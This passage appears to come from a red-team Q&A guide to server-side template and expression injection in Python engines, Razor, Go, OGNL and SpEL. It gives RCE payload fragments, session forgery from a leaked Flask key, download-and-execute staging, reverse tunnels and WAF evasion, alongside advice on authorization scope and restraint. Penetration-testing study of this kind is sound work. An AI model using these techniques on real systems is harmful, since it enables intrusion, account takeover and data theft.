**A3**: Cheetah uses `$var`/`#` directives, can do `#import`+`$os.system(...)`; Genshi goes through XML template `${}`. Once you identify the specific engine, use its code-evaluation syntax. Most Python-family engines besides Jinja2 have no sandbox by default, so the RCE bar is low; the key is triaging the engine correctly first.
**Q4**: Triage probes all fail to evaluate, can't determine the specific Python engine. Where to pivot when blocked?
**A4**: Pivot to error-driven: send syntax-breaking payloads and look at the exception stack; Mako/Cheetah's exception class names and file path signatures are distinctive. If that fails, narrow candidates by framework prior (which web framework is used often pairs with which template), and try each one's code-embedding syntax.

### .NET Razor / ASP.NET Template Injection
**Q1**: Target is a .NET stack, suspect template injection. How to probe?
**A1**: ASP.NET classic `<%= 7*7 %>` (WebForms) or Razor's `@(7*7)`. Try both to see if 49 appears. Razor is .NET's modern mainstay; the injection point is often in features allowing user-supplied Razor templates (e.g. RazorEngine dynamic compilation scenarios).
**Q2**: Razor evaluated. How to construct RCE?
**A2**: Razor embeds C# directly: `@{ System.Diagnostics.Process.Start("cmd","/c whoami"); }` or call `System.IO` to read/write files. RazorEngine dynamically compiling user templates = directly compiling and executing arbitrary C#, RCE straight away.
**Q3**: What about ASP Classic / old WebForms' `<%%>`?
**A3**: If these can inject server-side code blocks, they can likewise execute VBScript/C#. But more often `<%%>` is a design-time template that doesn't accept runtime user input, so the injection surface is small. Confirm whether user input is truly compiled as a template, not just displayed.
**Q4**: .NET template injection won't break through. Where to pivot when blocked?
**A4**: Pivot to orthogonal .NET surfaces: ViewState deserialization (with machineKey you can forge), JSON.NET/BinaryFormatter deserialization, `__VIEWSTATE` tampering. If SSTI's arbitrary read can read `web.config` to get machineKey, pivot directly to the ViewState chain for RCE — switch entry.

### Limited Injection in Go text/template
**Q1**: Backend is Go, `{{7}}`-style syntax responds. Can Go templates RCE?
**A1**: First, crucially distinguish `text/template` from `html/template`. Go templates are "data-driven," unlike Jinja2 which can evaluate arbitrarily — they can only access the passed-in data and registered functions. `{{7*7}}` doesn't even support arithmetic. Don't expect to climb chains like Python.
**Q2**: Then where's the value of Go template injection?
**A2**: Mainly info leakage: `{{.}}` prints the entire context data structure, possibly leaking sensitive objects passed to the template (user info, config, internal fields). `{{.Password}}`-style can read fields that shouldn't be rendered. The value is in unauthorized data reading, not RCE.
**Q3**: What if a dangerous function happens to be registered in the context?
**A3**: Then that's the RCE entry — if the app registered a custom function capable of executing commands/calling the system for the template (in `FuncMap`), `{{callDangerousFunc}}` can trigger it. Auditing which template functions the app registers is key to Go SSTI.
**Q4**: Go template confirmed to only read data, no RCE. Where to pivot when blocked?
**A4**: Pivot to "maximize data leakage + switch bugs." Use `{{.}}`/field traversal to squeeze the context's sensitive data dry (may contain tokens/internal structure), feed to other attacks. RCE goes through other surfaces of the Go app (SSRF, path traversal, deserialization); don't force RCE on Go templates.
### Distinguishing OGNL / SpEL Expression Injection from Template Injection
**Q1**: The injection point evaluates but doesn't look like template syntax — more like a pure expression (e.g. Struts' OGNL). How do I tell them apart?
**A1**: Separate "template engine" from "expression engine." OGNL (Struts2/OGNL) and SpEL (Spring) are expression languages; the injection form is a parameter value being evaluated as an expression (e.g. `%{7*7}`, `#{7*7}`), and there aren't necessarily template tags. The criterion: is the injection point in a Struts parameter name / OGNL context, or at a Spring `@Value`/SpEL evaluation site?
**Q2**: Confirmed it's OGNL — what's the RCE skeleton?
**A2**: Classic OGNL goes through `#context`/`@java.lang.Runtime@getRuntime().exec()`, and you first need to bypass Struts' security context (`_memberAccess`). Historically many Struts2 S2-xxx issues were OGNL sandbox bypasses. The core is setting `allowStaticMethodAccess` or using `(new ...)`.
**Q3**: What if it's SpEL?
**A3**: SpEL goes through `T(java.lang.Runtime).getRuntime().exec(...)` or `new ProcessBuilder(...)`, sharing the same origin as SpEL inside Thymeleaf. Injection points are often in Spring expression evaluation scenarios (`@Value`, Spring Security expressions, misuse of the SpEL API).
**Q4**: The OGNL/SpEL sandbox won't break — blocked, where do I pivot?
**A4**: Pivot to the known bypass chain for the corresponding version (Struts2/Spring sandbox bypasses have a clear CVE lineage — pick by version), or downgrade to using the expression for info disclosure/SSRF. If that still fails, switch to other bugs in the app. Look up material treating it as "expression injection" rather than "template injection" — that's the right direction.

### Full Chain from Jinja2 Key Leak to Session Forgery
**Q1**: Jinja2 can read config but RCE is blocked by the sandbox; I read the Flask `SECRET_KEY`. How do I turn that into privilege escalation next?
**A1**: SECRET_KEY is the Flask session signing key. With it you can forge arbitrary session cookies — change your own session to `admin`/privileged fields, sign it, replay it, and access as administrator directly. This is the classic "read key → forge identity" escalation; no RCE needed.
**Q2**: How do I confirm the forgery succeeded and find the right field to forge?
**A2**: First decode your existing cookie to see the structure (decodable with the key), and observe which fields exist (user_id/role/is_admin). Change the key field and re-sign. Criterion: after replay, being able to access admin functionality that was previously 403 means success.
**Q3**: What if what I read is another framework's key (Django/Rails)?
**A3**: Same idea but different mechanics: Django's SECRET_KEY can be used to forge signatures/password-reset tokens; Rails' `secret_key_base` is even nastier — cookies it signs may trigger deserialization, and obtaining it often equals RCE. Determine the key's "maximum destructive use" per framework.
**Q4**: I read the key but forging the session has no escalation effect (privileges aren't in the cookie) — blocked, where do I pivot?
**A4**: Pivot to the key's other uses: forging signed password-reset/email-verification tokens, predicting CSRF tokens, decrypting encrypted data. If all fail, go back to SSTI to keep hunting RCE or switch bugs. The key is an asset — squeeze its value from another angle, don't fixate on session forgery alone.

### Short Payload Strategy When Input Length Is Limited
**Q1**: The injection point has a length limit (e.g. only a few dozen characters), and the full RCE chain won't fit. What do I do?
**A1**: First think "can I split the payload." SSTI often allows multi-request stepping: step one uses a short payload to set a variable/write half, step two continues. Or use parameter smuggling — write only a very short reference in the template body and put the long payload in another parameter with no length limit.
**Q2**: The engine supports variable assignment — how do I exploit that to compress?
**A2**: Use the engine's assignment syntax to split the long expression into multiple short assignments accumulated (Jinja2's `{% set %}`, Velocity's `#set`, Mako's code blocks), build across multiple requests, and trigger on the last one. Spread the length limit from "single" to "multiple."
**Q3**: Only one injection opportunity and a hard length limit — how do I pick the shortest chain?
**A3**: Pick the engine's shortest global shortcut (Jinja2 uses `lipsum`/`cycler` to reach os directly, several times shorter than subclasses; Mako uses `os` directly). Prefer short primitives like "read one file" or "download and execute" — use a short command to pull a large payload to a foothold and then execute, outsourcing the length problem to phase two.
**Q4**: No matter how I compress it, it exceeds the limit — blocked, where do I pivot?
**A4**: Pivot to other injection points: other SSTI carriers in the same app with no length limit (POST body, header, stored fields). Length limits are often only on a certain frontend field; switching entry points often has no such limit.

### Locating the Real Rendering Layer in Multi-Layer Rendering
**Q1**: The request goes frontend → gateway → multiple microservices; SSTI evaluates but I don't know which layer renders it. How do I locate it?
**A1**: Use out-of-band layered probes: embed an expression in the payload that can send a DNS/HTTP callback, and see which egress IP the callback comes from — that's the network segment of the service actually rendering. Different layers have different egress IPs; one test tells you.
**Q2**: Why must I know which layer renders?
**A2**: Because the rendering layer determines: which engine's exploit chain to use, which machine RCE lands on, what internal network is reachable, and the egress policy. A payload aimed at the wrong layer is ineffective, and the value of the foothold you get also depends on whether it's an edge gateway or a core service.
**Q3**: The callback info is also flattened by the gateway's unified egress, so I can't distinguish layers. What do I do?
**A3**: Pivot to layer-level characteristics of errors/delays: different layers have different error page formats, response delay baselines, and timeout behavior. Or read environment identifiers in the payload (hostname, internal IP, environment variables) to judge the landing point. Make the first command after RCE be `hostname`/`ip a` to self-identify.
**Q4**: Confirmed rendering is in a deep internal service (several hops away in front), can't reach it for secondary exploitation — blocked, where do I pivot?
**A4**: Pivot to the "use the rendering layer as a jump host" idea: since you can execute in the deep service, use it to set up a reverse tunnel/proxy callback, turning the deep foothold into an internal network entry. Being unable to reach it isn't a problem — make it connect out actively. If egress is also blocked, use SSTI's HTTP heartbeat-style command channel (relayed back through the original request path).

### Probe Idempotency: Avoid Breaking the Page and Being Unable to Retest
**Q1**: I worry the payload has side effects (changing data, erroring and locking up functionality), making the injection point useless after one use. How do I design probes?
**A1**: In the detection phase, stick to the "read-only, idempotent, no side effects" principle: use `{{7*7}}` pure computation, `{{7*'7'}}` pure string, and never send write operations, deletions, or state-changing payloads during detection. First confirm evaluation and the engine, then cautiously escalate to side-effecting exploitation.
**Q2**: The injection point is stored-type "save then display," and repeated injection pollutes data. What do I do?
**A2**: Use unique recoverable markers: each injection carries a distinct random string for identification and later cleanup; prefer operating on test accounts/sandbox data; record the location of each injection for reproduction and cleanup. Avoid polluting production data while ensuring traceability.
**Q3**: The payload triggered a 500 that made the whole feature unusable, and I can't test further. How do I recover?
**A3**: If malformed data was stored in the DB causing every load to crash, you need to overwrite it back with a valid value to restore functionality. So before side-effecting exploitation, think through the "rollback path." During detection, prefer non-persisted parameters (GET/temporary) over persisted fields.
**Q4**: I've already broken the injection point and can't retest — blocked, where do I pivot?
**A4**: Pivot to other injection points of the same kind (other fields in the same feature / other endpoints often have the same bug), or switch sessions/environments and start over. Also lock in the lesson: for high-value points going forward, verify on a side channel first before touching the main target. Red teams must protect their own attack surface from themselves.

### Authorization Boundaries and Blast Radius Control
**Q1**: SSTI looks like it can RCE — what should I think about first from a "competition/authorization" angle before acting?
**A1**: Think about blast radius first. The first RCE command must never be destructive (`rm`, changing data, stopping services). Do harmless reconnaissance first (`whoami`/`id`/`hostname`), confirm the landing point, privileges, and whether it's within the authorized scope, then decide the next step. A red team's professionalism shows in restraint.
**Q2**: I got a shell and found this is a production system with real user data. How do I exercise restraint?
**A2**: Follow the "prove exploitability and stop" principle: the goal is to prove risk (what can be read, where you can reach), not to cause damage. Avoid downloading real users' sensitive data, avoid persistent damage. Capturing minimal PoC evidence (e.g. partially masked content read from config) is enough.
**Q3**: Will a reverse shell / planting a backdoor cross the line?
**A3**: Depends on the authorized scope. If authorization includes post-exploitation, yes, but use a controllable, recoverable channel and keep cleanup records; if authorized only to "prove RCE," stop once you have execution evidence. Check actions against the authorization letter's boundaries.
**Q4**: I find I can move laterally to systems outside the authorized scope, blocked by the "wall" (boundary). What do I do?
**A4**: This isn't a technical wall but an authorization wall — stop at the boundary, record "a lateral path exists" as a finding to report, and don't actually cross it. Pivot: keep deepening within the authorized scope, and write the out-of-scope part into the report so the client knows the risk. Compliance is a red line a red team must not cross.

### White-Box Feedback Loop After Reading Source via SSTI
**Q1**: SSTI can read files, and I read the app source. How do I upgrade the black-box approach to white-box?
**A1**: Immediately switch from "guessing" to "looking." Read the source to locate: the exact template rendering code (confirm engine/sandbox config), other undiscovered injection points and dangerous functions, hardcoded keys/credentials, internal interfaces and auth logic. White-boxing gives every subsequent step a basis and greatly speeds things up.
**Q2**: Which files to read first?
**A2**: By ROI: entry configuration (routing/middleware/framework config), config files containing keys, authentication/authorization modules, controllers handling user input, dependency manifests (to find known-vulnerable components). The goal is to quickly build an attack surface map of the app.
**Q3**: Reading the source reveals the current SSTI point's sandbox is truly locked down. How do I find new breakthroughs under white-box?
**A3**: Find other bugs in the source: deserialization points, command concatenation, SQL concatenation, other template rendering points (inconsistent protection), auth flaws. Under white-box, vulnerability auditing is far more efficient than black-box blind testing — the greatest value of reading source via SSTI is laying the whole app open for audit.
**Q4**: The source is a compiled artifact/encrypted and unreadable, blocking white-boxing via file reads — blocked, where do I pivot?
**A4**: Pivot to reading runtime-readable info: config files, logs, environment variables, `/proc`, dependency library files (decompile/look up known CVEs). If you can't read source, read "environment and dependencies" — you can still infer the attack surface. Or go back to black-box and continue; white-box is only an accelerator, not the only path.

### Single-Point Time Box and Pivot Rhythm (Meta-Decision)
**Q1**: I've spent a long time on one SSTI point and still haven't broken through. How do I judge whether to continue or pivot?
**A1**: Set a time box. Give a single point an explicit budget (e.g. a number of attempts / fixed duration), and at the deadline force an evaluation: is there a trend of progress (gradually bypassing more filters) or spinning in place. With a trend, continue; spinning in place, suspend and pivot to other surfaces, avoiding the sunk-cost trap.
**Q2**: How do I judge whether this point is "worth grinding on"?
**A2**: Weigh three factors: the payoff of breaking this point (can it reach RCE/core data?), the nature of the current blocker (is it missing one payload trick, or does it need a 0day?), and whether there are alternative paths (are there easier bugs elsewhere?). High payoff + missing trick → continue; low payoff or needs 0day + alternatives exist → pivot.
**Q3**: After pivoting away, should I keep a record of this point?
**A3**: Absolutely. Keep "confirmed SSTI but blocked by some protection" as intelligence (engine, version, where it's stuck, what's been tried), so you can come back later with new info (e.g. read source, found a key). Suspending ≠ giving up; it's scheduling.
**Q4**: All paths are stuck (everything blocked) — how should the overall rhythm go?
**A4**: Pivot to "broad re-scanning": go back to information gathering, expand the attack surface (new subdomains/new ports/new features/new parameters), where there are often untested injection points. The standard move when a red team is stuck is to fall back to reconnaissance and expand surface, not to grind at a dead point. If depth won't move, switch to breadth.

### When to Use Automated SSTI Tools and Their Limits
**Q1**: Manual probing is slow — should I just go all-in with automated SSTI tools (tplmap-style)?
**A1**: Depends on the scenario. With sufficient authorization, non-hardened targets, and wanting quick confirmation, automated tools can run multi-engine probes and common exploit chains in one go, saving manual work. But know their limits: payload signatures are obvious and easily blocked instantly by WAF, easily alert defenses, and basically ineffective against atypical injection points (stored/multi-layer rendering/custom filtering).
**Q2**: The tool reports "likely injectable" but no shell — what do I do?
**A2**: Don't just trust the tool's conclusion. Go back to manually verify the engine and injection point the tool reported, and construct a more fitting payload yourself per the engine's characteristics. Tools are good at "discovery," not at "bypassing a specific environment's protection" — the last mile of sandbox escape/WAF bypass almost always has to be manual.
**Q3**: The target has a WAF, and running the automated tool gets my IP banned — blocked, where do I pivot?
**A3**: Pivot to pure manual low-and-slow probing: design your own idempotent, encoded, triaged minimal probes, controlling frequency and signature. In hardened environments, automated tools are a liability (fast exposure, low hit rate). Manual stealth and flexibility are the only viable path here.
**Q4**: Both tool and manual confirm SSTI but neither can achieve exploitation — overall pivot?
**A4**: Go back to the root-cause triage (sandbox/blacklist/environment restriction), judge the nature of each item, then decide whether to escape, bypass, or downgrade to extract value. The tool failing only means "the standard chain is ineffective," not that the bug is worthless — pivot to manual deep-diving or switch attack surface; don't sentence it to death just because the tool failed.
